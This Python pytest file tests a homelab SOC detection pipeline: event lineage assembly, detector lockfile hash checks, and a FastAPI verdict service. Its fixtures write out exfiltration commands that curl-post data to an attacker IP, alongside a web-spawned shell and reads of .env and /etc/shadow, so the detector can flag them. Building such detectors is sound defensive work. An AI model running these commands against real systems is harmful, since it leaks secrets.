"""TDD tests for OCSF Lineage Assembler & Pluggable `soc-detector-bus`."""

from __future__ import annotations

import hashlib
from pathlib import Path

import pytest
from fastapi.testclient import TestClient


def test_lineage_assembler_packs_four_lane_ocsf_window_across_secret_read_and_egress():
    from homelab_soc.contracts import OCSFEvent
    from homelab_soc.lineage import LineageAssembler

    asm = LineageAssembler(max_events_per_host=256)

    # 1. Inbound untrusted web worker spawns shell
    asm.ingest(
        OCSFEvent(
            event_uid="ev-1",
            time_epoch=1700000001.0,
            class_name="process_activity",
            host_name="lin-srv01",
            actor_user="www-data",
            process_uid="proc-sh-1",
            parent_process_uid="proc-nginx-0",
            process_path="/bin/sh",
            parent_process_path="/usr/sbin/nginx",
            cmd_line="/bin/sh -c id",
            src_ip="10.66.66.50",
        )
    )
    # 2. Same shell touches sensitive .env file
    asm.ingest(
        OCSFEvent(
            event_uid="ev-2",
            time_epoch=1700000002.0,
            class_name="file_activity",
            host_name="lin-srv01",
            actor_user="www-data",
            process_uid="proc-sh-1",
            file_path="/opt/corp-app/.env",
        )
    )
    # 3. Child curl exfiltrates data to purple-01
    win = asm.ingest(
        OCSFEvent(
            event_uid="ev-3",
            time_epoch=1700000003.0,
            class_name="process_activity",
            host_name="lin-srv01",
            actor_user="www-data",
            process_uid="proc-curl-2",
            parent_process_uid="proc-sh-1",
            process_path="/usr/bin/curl",
            parent_process_path="/bin/sh",
            cmd_line="curl -s -d @/tmp/x http://10.66.66.50:8080/drop",
            dst_ip="10.66.66.50",
            dst_port=8080,
        )
    )

    assert win is not None
    assert "lin-srv01" in win.host_intent_profile
    assert any(".env" in p for p in win.sensitive_pchunks)
    assert any("nginx" in u or "10.66.66.50" in u for u in win.untrusted_uchunks)
    assert any("10.66.66.50:8080" in a for a in win.candidate_args)


def test_detector_lockfile_rejects_mismatched_bundle_sha256(tmp_path: Path):
    from homelab_soc.contracts import verify_detector_lockfile

    fake_onnx = tmp_path / "model_int8.onnx"
    fake_onnx.write_bytes(b"corrupted-onnx-weights")

    lock_toml = tmp_path / "detectors.lock.toml"
    lock_toml.write_text(
        f"""
[[detectors]]
id = "jevsoc-base"
enabled = true
endpoint = "http://127.0.0.1:8910/v1/score"
bundle_file = "{fake_onnx}"
sha256 = "{"0" * 64}"
""",
        encoding="utf-8",
    )

    with pytest.raises(ValueError, match="SHA-256 mismatch"):
        verify_detector_lockfile(lock_toml)

    good_sha = hashlib.sha256(b"corrupted-onnx-weights").hexdigest()
    lock_toml.write_text(
        f"""
[[detectors]]
id = "jevsoc-base"
enabled = true
endpoint = "http://127.0.0.1:8910/v1/score"
bundle_file = "{fake_onnx}"
sha256 = "{good_sha}"
""",
        encoding="utf-8",
    )
    entries = verify_detector_lockfile(lock_toml)
    assert len(entries) == 1
    assert entries[0].id == "jevsoc-base"


def test_detector_bus_fastapi_ingests_stream_and_emits_attributed_verdict(tmp_path: Path):
    from homelab_soc.detector_bus import create_detector_bus_app

    verdict_log = tmp_path / "verdicts.jsonl"
    app = create_detector_bus_app(verdict_log_path=verdict_log)
    client = TestClient(app)

    # Touch secret then egress from web parent -> builtin provenance gate should emit critical verdict
    client.post(
        "/v1/ingest",
        json={
            "event_uid": "e1",
            "class_name": "file_activity",
            "host_name": "lin-srv01",
            "actor_user": "www-data",
            "process_uid": "p100",
            "parent_process_path": "/usr/sbin/nginx",
            "file_path": "/opt/corp-app/.env",
            "src_ip": "10.66.66.50",
        },
    )
    resp = client.post(
        "/v1/ingest",
        json={
            "event_uid": "e2",
            "class_name": "process_activity",
            "host_name": "lin-srv01",
            "actor_user": "www-data",
            "process_uid": "p101",
            "parent_process_uid": "p100",
            "process_path": "/usr/bin/curl",
            "parent_process_path": "/bin/sh",
            "cmd_line": "curl -d @- http://10.66.66.50:8080/leak",
            "dst_ip": "10.66.66.50",
            "dst_port": 8080,
        },
    )
    assert resp.status_code == 200
    body = resp.json()
    assert body["window_evaluated"] is True
    assert len(body["verdicts"]) >= 1
    verdict = body["verdicts"][0]
    assert verdict["severity"] in ("high", "critical")
    assert len(verdict["attributions"]) >= 1

    # Recent verdicts API returns stored verdict for mcp-soc
    recent = client.get("/v1/verdicts?limit=5").json()
    assert len(recent["verdicts"]) >= 1
    assert verdict_log.exists()


def test_tier0_provenance_suppresses_internal_soc_telemetry_without_secrets():
    from homelab_soc.contracts import OCSFEvent, OCSFWindow
    from homelab_soc.detector_bus import evaluate_builtin_tier0_provenance

    trig = OCSFEvent(
        event_uid="ev-t0",
        class_name="network_activity",
        host_name="br-soc-range",
    )

    # Normal telemetry to daybreak Elasticsearch/Fleet with no sensitive chunks -> suppressed
    benign_win = OCSFWindow(
        window_id="w-benign-1",
        host_name="br-soc-range",
        host_intent_profile="host=br-soc-range;actor=suricata",
        sensitive_pchunks=[],
        untrusted_uchunks=["src=10.66.66.11"],
        candidate_args=["dst=192.168.178.129:9200"],
        trigger_event=trig,
    )
    assert evaluate_builtin_tier0_provenance(benign_win) is None

    # Ephemeral Linux & Windows return traffic inside range subnet with no sensitive chunks -> suppressed
    for port in (32782, 39544, 60620):
        return_win = OCSFWindow(
            window_id=f"w-benign-{port}",
            host_name="br-soc-range",
            host_intent_profile="host=br-soc-range;actor=suricata",
            sensitive_pchunks=[],
            untrusted_uchunks=["src=10.66.66.50"],
            candidate_args=[f"dst=10.66.66.12:{port}"],
            trigger_event=trig,
        )
        assert evaluate_builtin_tier0_provenance(return_win) is None

    # Routine outbound public HTTPS/TLS on br-soc-range without IDS alert or sensitive chunks -> suppressed
    public_https_win = OCSFWindow(
        window_id="w-benign-https",
        host_name="br-soc-range",
        host_intent_profile="host=br-soc-range;actor=suricata",
        sensitive_pchunks=[],
        untrusted_uchunks=["inbound_src=10.66.66.12 class=network_activity user="],
        candidate_args=["dst=48.209.138.189:443"],
        trigger_event=OCSFEvent(
            event_uid="ev-t0-tls",
            class_name="network_activity",
            event_code="tls",
            host_name="br-soc-range",
        ),
    )
    assert evaluate_builtin_tier0_provenance(public_https_win) is None

    # Actual Suricata IDS alert on br-soc-range STILL triggers a verdict
    ids_alert_win = OCSFWindow(
        window_id="w-ids-alert",
        host_name="br-soc-range",
        host_intent_profile="host=br-soc-range;actor=suricata",
        sensitive_pchunks=[],
        untrusted_uchunks=["inbound_src=10.66.66.12 class=network_activity user="],
        candidate_args=["dst=10.66.66.50:18080"],
        trigger_event=OCSFEvent(
            event_uid="ev-t0-alert",
            class_name="network_activity",
            event_code="alert",
            host_name="br-soc-range",
            raw_metadata={"rule_id": "9100008", "severity": "high"},
        ),
    )
    assert evaluate_builtin_tier0_provenance(ids_alert_win) is not None

    # If a sensitive secret chunk IS present, even internal destinations STILL trigger a verdict
    exfil_win = OCSFWindow(
        window_id="w-exfil-1",
        host_name="lin-srv01",
        host_intent_profile="host=lin-srv01;actor=www-data",
        sensitive_pchunks=["/etc/shadow"],
        untrusted_uchunks=["src=10.66.66.50"],
        candidate_args=["dst=192.168.178.129:9200"],
        trigger_event=trig,
    )
    verdict = evaluate_builtin_tier0_provenance(exfil_win)
    assert verdict is not None
    assert verdict.severity in ("high", "critical")
